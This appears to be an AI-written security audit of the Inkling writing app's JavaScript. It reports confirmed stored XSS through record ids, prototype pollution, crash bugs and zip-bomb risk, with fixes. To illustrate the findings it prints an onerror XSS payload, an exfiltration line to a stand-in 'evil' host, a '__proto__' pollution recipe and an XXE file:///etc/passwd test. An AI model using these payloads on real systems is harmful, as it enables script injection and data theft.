# Inkling web app JavaScript security audit (src/js/*.js, src/index.html)

Method: read the source, enumerated sinks with grep, and ran dynamic checks in Playwright/Chromium (/opt/pw-browsers/chromium-1243) against index.html, plus a scratch copy that exposes the IIFE internals for testing (`window.__T`; the copy lives only in the scratchpad, and the repo was not modified). Projects were planted through localStorage `inkling:project`, which goes through the same `normalize()` gatekeeper as desktop `project.json`, shared-folder merges (`mergeIn` → `normalize(r.out)`), JSON backup restore (33-export.js:1159), Series sources (12-series.js:33/53) and Word import (34-import.js:602). Every `normalize(` call site is listed under Q3.

Sources: the web was not reachable from this session (cheatsheetseries.owasp.org and www.electronjs.org did not resolve, so the network settings would need to allow them). Every finding below cites the repository file and line, plus the result of a test I ran. I did not quote outside guidance. I recommend no fix that relies on a third-party claim.

Sink counts (grep over src/js):
- `innerHTML` 119 lines, `insertAdjacentHTML` 4, `outerHTML` 5, `srcdoc` 2, `contentDocument.write` 1 (33-export.js:731, `printHtml`), `DOMParser` 2.
- Not present: `eval(`, `new Function`, string `setTimeout`, `document.write` on the main document, `window.open`, `target="_blank"`.
- `esc(` calls: 545. `CSS.escape`: 0.
- 226 places put a value into a `data-*="…"` attribute by concatenation; only 16 of them go through `esc()`. The rest are mostly record ids.
- About 21 `querySelector`/`$()` calls build an attribute selector from an id without escaping it.

## Q1. innerHTML sinks: stored or imported values without esc(), or escaped for the wrong context

### Takeaway
Text values (titles, names, aliases, labels, fields, notes, pins, cards, book matter, presence names) are escaped consistently. Record ids are not escaped, and `normalize()` accepts any string as an id. A crafted project, backup, shared project.json or Series source therefore gets script running in Inkling as soon as the binder draws. Confirmed by test. This is the one high-severity finding.

### Cited Findings
- **F1. Stored XSS through record ids (HIGH; confirmed by test).** `esc` is defined at src/js/01-core.js:16, but ids are concatenated raw. Example: src/js/19-binder.js:187-191 `'" data-sid="' + id + '">'` for scenes, and the `data-id="' + e.id` in the story page rows around 19-binder.js:440. `normalize()` (src/js/02-project-data.js:365 onward) keeps ids as `String(x.id)` with no character check: `meta.tls`, `meta.nts`, `meta.ols`, `rms`, `fts`, outline items, ideas, stickies (src/js/20-scene-editor.js:746-756), chapter and scene ids, and the keys of `meta.ents`/`meta.scenes`.
  - Test 1 (`t1.js`): I changed one scene id and one chapter id to `x"><img src=x onerror="window.__pwnScene=1">`. On reload both payloads ran (`{scene:1, ch:1}`). The page also threw `querySelector … is not a valid selector`.
  - Test 2 (`t6.js`): I renamed every id in the sample project the same way. 16 different ids ran script just from the binder and first view: scenes `s_*`, chapters `c_*`, story pages `e_*`, notes `n_*`, outline `o_*`, timeline `t_*`, relationship map `m_*` and family tree `f_*`.
  - Nested ids (lanes, cards, pins, nodes, people, unions, setups, threads) use the same `data-*="' + x.id + '"` pattern; 26-timeline.js has 28 such sites and 25-relationships-trees.js has 28. Their views failed earlier with selector errors, so I did not run each one separately.
  - **Realism:** high on shared projects. Any co-writer, or anything else that can write to the synced folder, can edit project.json by hand. The same goes for anyone who sends a "backup" .json or a project used as a Series source.
  - **Impact in the desktop app:** the CSP is `script-src 'unsafe-inline'` (desktop/scripts/prepare.js:59), which allows inline event handlers, so `onerror=` runs. Injected script gets the full `window.inklingDesktop` bridge (desktop/preload.js: `list`, `load`, `read`, `save`, `trash`, `shareMove`, `unlink`, `restoreBackup`, `saveFile`, `pdf`, …). It can read and overwrite or trash any project. `connect-src` blocks fetch/XHR, but `will-navigate` passes any http(s) URL to `shell.openExternal` (desktop/main.js:900-904). A script can therefore send data out with `location='https://evil/?d='+…`, which opens in the user's browser. I confirmed this by reading the code; I did not run it. The script also travels: it is saved back into the shared project and runs for every co-writer.
  - **Impact in a browser or the Claude artifact:** access to localStorage (every project and picture) and to `window.claude` capabilities (db, assets, downloads).
  - **Fix:**
    - (a) In `normalize()` (and `normFrom`, `normMap`, `normRm`, `normFt`, `normTl`, `normThreads`, `normSetups`, `normStickies`, the trash and snapshot normalizers in `ADD_DOCS`), accept ids only if they match `/^[A-Za-z0-9_-]{1,64}$/`. `uid()` (01-core.js:22) only ever makes `[a-z0-9_]`. Drop or re-id records that fail, and rewrite references to them. This one choke point fixes every sink.
    - (b) Defence in depth: wrap ids in `esc()` in attributes, and use `CSS.escape()` in selectors.
    - (c) Desktop: move to a CSP without `'unsafe-inline'` for scripts (a hash or nonce for the single inline script, and no inline handlers). Then an injected attribute cannot run even if escaping is missed. Inkling attaches its handlers with addEventListener, but check there are no `on*=` attributes in templates before switching.
- **Text values are escaped correctly (confirmed by test).**
  - Test `t4.js`: I replaced all 302 string values (except ids and enums) with `X"'><img src=x onerror=__p(N)>` and drew 32 views: every scene, story page, timeline, note, outline, map and tree, corkboard, sessions, settings, help, room, continuity, layout, planner, trash, world, series, book, preview, and the story tabs pace, cast, threads, setups and arcs. Nothing ran; the payload appeared as text 17 times.
  - Test `t5.js`: added enum and reference fields (`color`, `kind`, `type`, `status`, `mode`, `fmt`, `scene`, `ent`, `lane`, `pov`, `place`, `of`, `a`, `b`). 412 values, nothing ran.
  - Test `t7.js`: also replaced numbers with payload strings (positions, sizes, days). 536 values, nothing ran.
- **Colours are validated before they reach styles.**
  - `hexOk`/`colOk`/`cssCol` (src/js/02-project-data.js:673-677) accept only `#rrggbb` or a known token name; anything else becomes `var(--accent)`.
  - Sticky colours are checked against `STK_COLORS` (20-scene-editor.js:753) and idea colours against `NT_COLORS` in `normalize()`. `inkOn()` checks `hexOk` first.
- **Picture sources are validated.**
  - `normPic` (src/js/03-pictures.js:34-48) allows `a` only as 32 hex characters and `f` only as `^[a-z0-9][a-z0-9_.-]{0,80}$`, clamps the numbers and checks shape/size against lists.
  - `picSrc` (03-pictures.js:89-103) URL-encodes the `inkpic://` parts. Every `<img src>` sink wraps the value in `esc()`, for example 03-pictures.js:318 and :576, 19-binder.js:445, 23-notes-maps.js:173.
  - Backup `imgs` must match `^data:image\/[\w+.-]+;base64,` (03-pictures.js:142).
- **Presence files are typed in main and escaped in the page.**
  - desktop/main.js:205-211 turns every field into a capped string or number. `paintHere`/`openHerePop`/`paintPals` (src/js/39-sharing.js:598 onward) escape names, host, scene title and version.
  - `toast()` escapes its message (06-inky.js:64-75). `say()` uses `textContent` (06-inky.js:44-50).
  - `ask(title, html)` escapes the title (40-desktop.js:15). The html argument is raw by design, and every caller I checked escapes names in it (07-inky-life.js:583-597, :605-610, 10-story-insights.js:520).
- **F2. Selector injection from presence `scene` (LOW; confirmed by reading).** src/js/39-sharing.js, inside `paintHere`: `document.querySelector('#binder .sc-btn[data-id="' + o.scene + '"]')`. `o.scene` comes from a co-writer's `.inkling-here/*.json`, capped at 40 characters but otherwise free (main.js:208). A value containing `"]` makes querySelector throw, so `paintHere` stops partway through the presence update; it cannot run script. Fix: `CSS.escape(o.scene)`, or check it against `S.meta.scenes` first.
- **F3. Dropping HTML onto the editor (LOW; not verified).** The editor is `contenteditable="true"` (20-scene-editor.js:151) with a `paste` handler that always calls `preventDefault` and keeps text only (20-scene-editor.js:172-193, `htmlChars` 34-import.js:387 parses with `DOMParser` and skips SCRIPT, IMG and SVG). There is no `drop` handler on the editor: grep finds drop listeners only at 03-pictures.js:552, 17-binder-menus.js:556 and 23-notes-maps.js:600. A drag-and-drop of rich HTML from another page therefore uses the browser's default insertion until `getText()`/`renderText()` redraw. The stored text stays plain because `fmtSerialize` keeps only text and b/i/u. While the HTML is in the page, though, a remote `<img>` could load in a plain browser; the desktop CSP blocks that. Chromium sanitises markup it drops into a page. I could not trigger a real drag in a headless test. Fix: add a `drop` handler on `#ed` that routes `text/html` through `htmlChars`, the same way as paste.

### Inferences
- The codebase follows a consistent rule: escape text, trust ids. The trust in ids is the single weak point, so validating ids in `normalize()` fixes the whole class at once.
- I could not exercise every UI state (context menus, the Series view with a loaded source, find results, the snapshot diff, every side panel). Grep found no unescaped `.name`/`.title`/`.label` concatenation into HTML. The candidates it turned up (10-story-insights.js:105-109 and :983-989) build warning text that is escaped where it is drawn; the setups and threads tabs passed the fuzz.

### Gaps
- I did not test the nested-id sinks (timeline lanes and cards, map pins, relationship nodes and edges, tree people and unions, outline items) one by one. They follow the same pattern and should be fixed by the same id check.
- I could not check outside guidance (OWASP, Electron) because the network blocked it.

## Q2. buildLinker() regex: injection or ReDoS

### Takeaway
No regex injection. `makeRe` escapes every special character, and the pattern is an alternation of literals, so there is no exponential backtracking. Unnormalised name types do crash the app at startup, though (confirmed by test).

### Cited Findings
- `makeRe` (src/js/04-text.js:16-28) escapes `[.*+?^${}()|[\]\\]` and sorts names longest first. That covers every special character outside a character class, and the result is a flat alternation inside fixed lookarounds. `saRegex` (15-search.js:21) and `findRe` (27-snapshots-find.js:393) escape the same way. The continuity regexes (09-continuity.js:186-205) are built only from the constant `CONT_COLORS`.
- **F4. Denial of service from a non-string name or alias (MEDIUM; confirmed by test).** `buildLinker` (04-text.js:44-54) calls `(n || '').trim()`. `normalize()` sets `e.aliases = Array.isArray(...) ? … : []` (02-project-data.js:465 area) but never makes `e.name` or the aliases strings.
  - Test `t3.js`: `name: 12345` or `aliases: [{}]` makes the page throw `(n || "").trim is not a function` at `init()`, and nothing is drawn (0 binder rows).
  - Test `t8.js`: replacing all strings with the number 7 caused `a.name.localeCompare is not a function` in every view.
  - A co-writer's project.json or a backup can stop the project opening until the file is fixed by hand.
  - Fix: in `normalize()`, coerce every name, title, alias, tag, label and text field with `String(…)` and cap its length; filter aliases to strings.
- ReDoS: matching costs roughly (text length × combined name length), not exponential. Very large alias lists would only slow typing. A cap on the number of aliases per page (say 50) and their length (say 100) would bound it. This is by reasoning; I did not time it.

### Inferences
- Type confusion is the realistic attack on the linker, not the regex itself.

### Gaps
- I did not measure performance with thousands of aliases.

## Q3. JSON import, restore, merge and normalizers: prototype pollution and type confusion

### Takeaway
`normalize()` can be made to pollute `Object.prototype` with fixed values (confirmed by test). The attacker cannot choose the values; the attack corrupts app behaviour and, together with F1 and F4, shows that `normalize()` needs strict own-key handling.

### Cited Findings
- **F5. Prototype pollution in `normalize()` (MEDIUM; confirmed by test).** 02-project-data.js:446-458: `c.scenes.filter(id => meta.scenes[id])` lets `"__proto__"` through, because `meta.scenes.__proto__` is `Object.prototype` and therefore truthy. The next lines then do the following:
  - `sc[id] = sc[id] || {}` gives `Object.prototype`;
  - `sc[id].stickies = …`, `sc[id].text = …`, `meta.scenes[id].words = …`, `.status = 'draft'`, `.title = 'Untitled scene'` write onto `Object.prototype`.
  - The ent loop (02-project-data.js:465-479, `en[id] = en[id] || {}`) does the same, setting `Object.prototype.fields` and `.pic`.
  - Test `t2.js`: I pushed `"__proto__"` into `chapters[0].scenes` and added an ent key `"__proto__"`. After reload, `({}).title === 'Untitled scene'`, `({}).text === ''`, `({}).stickies` is `[]`, `({}).fields` is `{}` and `({}).words === 0`, with no errors shown.
  - Ids such as `constructor` or `toString` also pass the truthiness checks.
  - Every object in the app then inherits `title` and `text`, which can silently change logic such as `x.title || default`.
  - Fix: the id check from F1 (which rejects `__proto__`). Also build maps with `Object.create(null)` or test `Object.hasOwn(meta.scenes, id)`.
- `mergeRecords`/`mergeMeta` (39-sharing.js:65-94, 96-185) write `out[id] = y` into new `{}` objects, so a `__proto__` id only changes that one temporary object's prototype. JSON round-trips in `normalize(r.out)` (39-sharing.js:415) then drop it. There is no deep or recursive merge gadget. By reading.
- `meta.gone`: `meta.gone[k] = +gn[k]` with `k='__proto__'` sets the prototype to a number, which JavaScript ignores. Harmless.
- `meta.writers` keys are cut to 60 characters, but `days` is passed through unnormalised (02-project-data.js:407-421). `meta.days` and `meta.mark` are not normalised either, but the fuzz showed bad values in them do not inject anything.
- Picture data in backups: the MIME pattern allows `image/svg+xml`. It is only ever shown in `<img>`, where SVG scripts do not run. On desktop, `adoptImages` saves it through `DESK.picSave` (03-pictures.js:147-151), so main.js decides how it is stored and served.
- `normalize()` call sites (all import paths pass through it): 05-saving.js:213, 12-series.js:33/53, 33-export.js:1136/1145/1159, 34-import.js:602, 39-sharing.js:415/457/472, 40-desktop.js:81/163, 41-boot.js:29/33.

### Inferences
- `normalize()` is the right single gatekeeper. Hardening it (ids, own keys, string types, length caps) closes F1, F4 and F5 together.

### Gaps
- I did not look for a pollution gadget that turns these fixed values into script. None is obvious.
- Backup file size limits were not tested. There is no explicit cap, only the localStorage quota.

## Q4. 34-import.js unzipFiles/docxRead: zip bombs, entry limits, DOMParser

### Takeaway
Entry handling is sensible: only three named entries are read, and the XML parser resists entity attacks. Decompression has no size cap, so a zip bomb can crash the tab.

### Cited Findings
- `unzipFiles(bytes, only)` (src/js/34-import.js:38-65) walks the central directory (`count` is at most 65535) and `docxRead` asks only for `word/document.xml`, `word/styles.xml` and `docProps/core.xml` (34-import.js:69). Entry names are never used as paths.
- **F6. Zip bomb / memory exhaustion (LOW to MEDIUM; confirmed by reading).** Deflated entries are fully expanded with `DecompressionStream('deflate-raw')` and `arrayBuffer()` (34-import.js:59-62). The uncompressed size is not checked and the output is not capped. A small .docx whose document.xml expands to gigabytes would exhaust memory and crash the tab or renderer. Nothing is saved, so no data is lost.
  - Fix: read the stream chunk by chunk and abort past about 200 MB, and reject entries whose central-directory uncompressed size (offset +24) is over the limit.
  - Bad offsets throw a RangeError from DataView, which is acceptable.
- DOMParser (34-import.js:72, `application/xml`). Test `t10.js` in this Chromium:
  - a billion-laughs document was rejected with "Maximum entity amplification factor exceeded";
  - an external entity `SYSTEM "file:///etc/passwd"` expanded to an empty string (no XXE).
- Pasted HTML is parsed with `DOMParser(text/html)` (34-import.js:388). Scripts and images do not run or load in a parsed document, and only text plus b/i/u flags are taken out.

### Inferences
- With an output cap, Word import is low risk.

### Gaps
- I did not build an actual zip-bomb .docx to measure the crash point.

## Q5. Exports: XML/XHTML escaping in EPUB/DOCX, print iframe, PDF HTML

### Takeaway
The exports are well escaped. Test `t9.js` filled every text field with `A&B<x>"q"'s ]]> \u0001 <img …> &amp;` and a `javascript:` link. Every XML file in the EPUB and DOCX parsed, no raw tag got through, and the `javascript:` link appeared only as text.

### Cited Findings
- `xe` (src/js/33-export.js:130-133) removes XML-illegal control characters and escapes `& < > "`. It does not escape `'`, which is fine because every attribute uses double quotes.
- Book links: `okUrl` (src/js/35-book.js:238) allows only `https?://` or `mailto:` with no spaces, quotes or angle brackets. `matterHtml` (35-book.js:240-265) writes `href="' + xe(url)`, and anything else becomes plain text.
- `t9.js` results: the 15 EPUB files (container.xml, the matter pages, ch1-2.xhtml, nav.xhtml, toc.ncx, content.opf) and the 7 DOCX parts all parsed as XML. `javascript:alert(1)` appeared only as text ("label: javascript:alert(1)"). The PDF HTML from `expPdfHtml` had 0 `href=` and no raw `<img`.
- EPUB file names and manifest ids are generated (`'ch' + (i + 1)`, 33-export.js ~596), not taken from data.
- The PDF running header is escaped in main (desktop/main.js:571-575, `esc(o.header)`).
- Iframes (print 37-print.js:284, preview 38-preview.js:127/345/433, browser print 33-export.js:725) are same-origin and have no `sandbox` attribute. Any markup that slipped through would run with the app's privileges, but none is known to slip through.
  - Defence in depth: try `sandbox="allow-same-origin"` without `allow-scripts` on the preview and print frames. The parent can still measure and drive them. Feasibility is untested; hyphenation and layout run from the parent.

### Inferences
- The export paths need no immediate changes.

### Gaps
- I did not fuzz the print layout (`printLayout`/`printDocHtml`) separately. It reuses `chapterHtml`/`matterHtml`, which the PDF HTML test covered.

## Q6. eval, new Function, string timers, document.write, target=_blank, window.open

### Takeaway
None are present, apart from one controlled `contentDocument.write` used to print.

### Cited Findings
- Grep counts over src/js: `eval(` 0, `new Function` 0, string `setTimeout('…')` 0, `window.open` 0, `_blank` 0. One `d.write(html)` into a new same-origin iframe for browser printing (33-export.js:729-732); its content is the escaped `expPdfHtml`.
- One `a.href = u` (33-export.js:43): a blob URL for downloads.
- Desktop: `setWindowOpenHandler` and `will-navigate` (desktop/main.js:896-904) deny in-app navigation but open any http(s) URL in the system browser. That is the exfiltration channel noted in F1.

### Inferences
- No code-execution primitives exist besides HTML injection, which makes F1 the key thing to fix.

### Gaps
- None.

---

### Summary of findings (by severity)

| # | Severity | Where | What an attacker can do | Fix |
|---|---|---|---|---|
| F1 | High (confirmed) | ids put raw into `data-*` attributes across about 210 sites, e.g. 19-binder.js:189; `normalize()` 02-project-data.js:365 onward does not check ids | Run script on project open via a shared project.json, backup, or Series source; on desktop, read, overwrite or trash any project through the `inklingDesktop` bridge, spread to co-writers, send data out via `shell.openExternal` | Allow only `/^[A-Za-z0-9_-]{1,64}$/` ids in every normalizer; `esc()` ids; `CSS.escape` in selectors; desktop CSP without `'unsafe-inline'` scripts |
| F4 | Medium (confirmed) | 04-text.js:47-48; names and aliases not made strings in `normalize()` | Stop the project opening (startup crash) | Coerce name, alias, title and text fields to capped strings |
| F5 | Medium (confirmed) | 02-project-data.js:446-479 | Prototype pollution (`Object.prototype.title='Untitled scene'`, `.text`, `.fields` …) | Reject `__proto__`/`constructor` ids; `Object.hasOwn`; `Object.create(null)` maps |
| F6 | Low/Medium (by reading) | 34-import.js:59-62 | A zip-bomb .docx crashes the tab | Cap the uncompressed size and stream with a limit |
| F2 | Low (by reading) | 39-sharing.js `paintHere` selector | Breaks the presence update | `CSS.escape` / check against scenes |
| F3 | Low (not verified) | no `drop` handler on `#ed` (20-scene-editor.js) | Dropped rich HTML sits in the page briefly (remote image in a browser) | Handle `drop` like `paste` |

Already done well: escaping of all text (545 `esc` calls; a fuzz of 536 values over 32 views ran nothing), validated colours (`cssCol`), validated picture records (`normPic`, the data-URL pattern), escaping in EPUB/DOCX/PDF (`xe`, `okUrl`), text-only paste, presence data typed in main, no eval or new Function, a desktop CSP that blocks network requests.

Test scripts (scratch, not in the repo): /tmp/claude-0/s/041036365396/scratchpad/t1.js … t10.js, and the hooked copy idx.html.
